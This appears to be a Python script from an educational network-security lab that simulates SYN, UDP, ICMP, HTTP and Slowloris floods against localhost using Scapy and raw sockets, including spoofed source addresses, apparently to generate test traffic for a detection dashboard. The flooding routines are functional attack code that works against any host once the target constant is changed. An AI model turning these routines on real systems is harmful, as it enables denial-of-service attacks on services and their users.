"""
============================================================
PHASE 6 - DDoS Traffic Simulator (Safe Lab Testing)
============================================================
File: simulate_ddos.py
Description:
    Safely simulates various DDoS attack types by sending
    synthetic packets to localhost (127.0.0.1) using Scapy.
    This is for EDUCATIONAL purposes in a lab environment.

    ⚠️  IMPORTANT: Only use on your own machine or with
    explicit permission. Never use on public networks.

    Attack Types Simulated:
      1. SYN Flood     (TCP SYN storm)
      2. UDP Flood      (UDP packet burst)
      3. HTTP Flood     (HTTP GET storm)
      4. ICMP Ping Flood
      5. Slow Loris    (slow connection simulation)
============================================================
"""

import sys
import time
import random
import socket
import threading
import argparse
from colorama import Fore, Style, init as colorama_init

colorama_init(autoreset=True)

TARGET_IP   = "127.0.0.1"   # Always target localhost for safety
TARGET_PORT = 8888           # Dummy port (nothing listens here)


# ─────────────────────────────────────────────────────────────
# 1.  Helper: Random Source IP (spoofed, lab only)
# ─────────────────────────────────────────────────────────────
def rand_ip():
    return ".".join([str(random.randint(1, 254)) for _ in range(4)])


def rand_port():
    return random.randint(1024, 65535)


# ─────────────────────────────────────────────────────────────
# 2.  SYN Flood Simulation (using raw socket or Scapy)
# ─────────────────────────────────────────────────────────────
def syn_flood(count: int = 500, delay: float = 0.001):
    """
    Simulate a SYN Flood attack.
    Sends TCP SYN packets to the target port.
    """
    print(Fore.RED + f"\n[SYN FLOOD] Sending {count} SYN packets to {TARGET_IP}:{TARGET_PORT}" + Style.RESET_ALL)

    try:
        from scapy.all import IP, TCP, send, conf
        conf.verb = 0

        for i in range(count):
            pkt = IP(src=rand_ip(), dst=TARGET_IP) / \
                  TCP(sport=rand_port(), dport=TARGET_PORT, flags="S",
                      seq=random.randint(0, 2**32-1))
            send(pkt, verbose=False)
            if (i+1) % 100 == 0:
                print(f"  [SYN] Sent {i+1}/{count} packets")
            time.sleep(delay)

    except ImportError:
        # Fallback: raw TCP connection storms
        print("[INFO] Scapy not available, using socket-based simulation")
        _socket_flood(count, delay)
    except PermissionError:
        print(Fore.YELLOW + "[WARN] Raw socket requires admin. Using socket simulation." + Style.RESET_ALL)
        _socket_flood(count, delay)

    print(Fore.GREEN + f"[SYN FLOOD] Complete — {count} packets sent!" + Style.RESET_ALL)


def _socket_flood(count, delay):
    """Fallback socket-based flood simulation."""
    sent = 0
    for _ in range(count):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.1)
            s.connect_ex((TARGET_IP, TARGET_PORT))
            s.close()
        except Exception:
            pass
        sent += 1
        time.sleep(delay)
    print(f"[SOCKET] Simulated {sent} connections")


# ─────────────────────────────────────────────────────────────
# 3.  UDP Flood Simulation
# ─────────────────────────────────────────────────────────────
def udp_flood(count: int = 500, payload_size: int = 1024, delay: float = 0.001):
    """Simulate UDP flood by sending large UDP packets."""
    print(Fore.RED + f"\n[UDP FLOOD] Sending {count} UDP packets ({payload_size} bytes each)" + Style.RESET_ALL)

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = random.randbytes(payload_size)

    for i in range(count):
        try:
            sock.sendto(payload, (TARGET_IP, TARGET_PORT))
        except Exception:
            pass
        if (i+1) % 100 == 0:
            print(f"  [UDP] Sent {i+1}/{count} packets")
        time.sleep(delay)

    sock.close()
    print(Fore.GREEN + f"[UDP FLOOD] Complete — {count} packets sent!" + Style.RESET_ALL)


# ─────────────────────────────────────────────────────────────
# 4.  ICMP Ping Flood
# ─────────────────────────────────────────────────────────────
def icmp_flood(count: int = 200, delay: float = 0.005):
    """Simulate ICMP ping flood using Scapy."""
    print(Fore.RED + f"\n[ICMP FLOOD] Sending {count} ICMP echo packets" + Style.RESET_ALL)
    try:
        from scapy.all import IP, ICMP, send, conf
        conf.verb = 0
        for i in range(count):
            pkt = IP(src=rand_ip(), dst=TARGET_IP) / ICMP()
            send(pkt, verbose=False)
            if (i+1) % 50 == 0:
                print(f"  [ICMP] Sent {i+1}/{count}")
            time.sleep(delay)
        print(Fore.GREEN + f"[ICMP FLOOD] Complete!" + Style.RESET_ALL)
    except (ImportError, PermissionError):
        print(Fore.YELLOW + "[WARN] ICMP flood requires Scapy + admin. Skipping." + Style.RESET_ALL)


# ─────────────────────────────────────────────────────────────
# 5.  HTTP GET Flood (targets a local HTTP server)
# ─────────────────────────────────────────────────────────────
def http_flood(count: int = 300, threads: int = 10, target_port: int = 5000):
    """
    Simulate HTTP GET flood against a local server.
    By default targets the dashboard on port 5000.
    """
    print(Fore.RED + f"\n[HTTP FLOOD] Sending {count} HTTP GET requests to localhost:{target_port}" + Style.RESET_ALL)
    import urllib.request

    sent_ok  = [0]
    sent_err = [0]
    lock     = threading.Lock()

    def _worker(n):
        for _ in range(n):
            try:
                urllib.request.urlopen(
                    f"http://{TARGET_IP}:{target_port}/api/stats",
                    timeout=1
                )
                with lock:
                    sent_ok[0] += 1
            except Exception:
                with lock:
                    sent_err[0] += 1

    per_thread = count // threads
    tlist = [threading.Thread(target=_worker, args=(per_thread,)) for _ in range(threads)]
    for t in tlist: t.start()
    for t in tlist: t.join()

    print(Fore.GREEN + f"[HTTP FLOOD] Complete — {sent_ok[0]} OK, {sent_err[0]} errors" + Style.RESET_ALL)


# ─────────────────────────────────────────────────────────────
# 6.  Slow Loris Simulation
# ─────────────────────────────────────────────────────────────
def slowloris(count: int = 50, hold_secs: float = 5.0, target_port: int = 5000):
    """
    Simulate Slow Loris: open many connections and hold them
    by sending partial HTTP headers slowly.
    """
    print(Fore.RED + f"\n[SLOWLORIS] Opening {count} slow connections to localhost:{target_port}" + Style.RESET_ALL)
    sockets = []

    for i in range(count):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(4)
            s.connect((TARGET_IP, target_port))
            s.send(f"GET /?q={random.randint(0,9999)} HTTP/1.1\r\n".encode())
            s.send(f"Host: {TARGET_IP}\r\n".encode())
            sockets.append(s)
        except Exception:
            pass

    print(f"  [SLOWLORIS] Holding {len(sockets)} connections for {hold_secs}s ...")
    time.sleep(hold_secs)

    # Send partial headers to keep alive
    for s in sockets:
        try:
            s.send(f"X-Slow: {random.randint(0,9999)}\r\n".encode())
        except Exception:
            pass

    for s in sockets:
        try: s.close()
        except: pass

    print(Fore.GREEN + f"[SLOWLORIS] Complete — released {len(sockets)} connections" + Style.RESET_ALL)


# ─────────────────────────────────────────────────────────────
# 7.  Mixed Multi-Vector Attack Simulation
# ─────────────────────────────────────────────────────────────
def multi_vector_attack():
    """Simulate a realistic multi-vector DDoS attack."""
    print(Fore.RED + "\n" + "═"*55)
    print("  ⚔️  MULTI-VECTOR DDoS SIMULATION STARTING")
    print("═"*55 + Style.RESET_ALL)

    print("\n[Phase 1] SYN Flood (30 seconds)...")
    t1 = threading.Thread(target=syn_flood, kwargs={"count": 300, "delay": 0.05})

    print("[Phase 2] UDP Flood (concurrent)...")
    t2 = threading.Thread(target=udp_flood, kwargs={"count": 200, "delay": 0.05})

    print("[Phase 3] HTTP Flood (concurrent)...")
    t3 = threading.Thread(target=http_flood, kwargs={"count": 200, "threads": 5})

    for t in [t1, t2, t3]: t.start()
    for t in [t1, t2, t3]: t.join()

    print(Fore.GREEN + "\n✅ Multi-vector simulation complete!\n" + Style.RESET_ALL)


# ─────────────────────────────────────────────────────────────
# 8.  CLI
# ─────────────────────────────────────────────────────────────
if __name__ == "__main__":
    parser = argparse.ArgumentParser(
        description="Safe DDoS Attack Simulator for Lab Testing"
    )
    parser.add_argument(
        "--attack",
        choices=["syn", "udp", "icmp", "http", "slowloris", "multi"],
        default="syn",
        help="Attack type to simulate"
    )
    parser.add_argument("--count",  type=int,   default=300)
    parser.add_argument("--delay",  type=float, default=0.005)
    parser.add_argument("--port",   type=int,   default=5000)
    args = parser.parse_args()

    print(Fore.CYAN + "\n" + "═"*55)
    print("  🧪 DDoS Attack Simulator — Educational Tool")
    print("  ⚠️  Use ONLY on your own machine!")
    print("═"*55 + Style.RESET_ALL)

    if args.attack == "syn":
        syn_flood(count=args.count, delay=args.delay)
    elif args.attack == "udp":
        udp_flood(count=args.count, delay=args.delay)
    elif args.attack == "icmp":
        icmp_flood(count=args.count, delay=args.delay)
    elif args.attack == "http":
        http_flood(count=args.count, target_port=args.port)
    elif args.attack == "slowloris":
        slowloris(count=50, hold_secs=5.0, target_port=args.port)
    elif args.attack == "multi":
        multi_vector_attack()
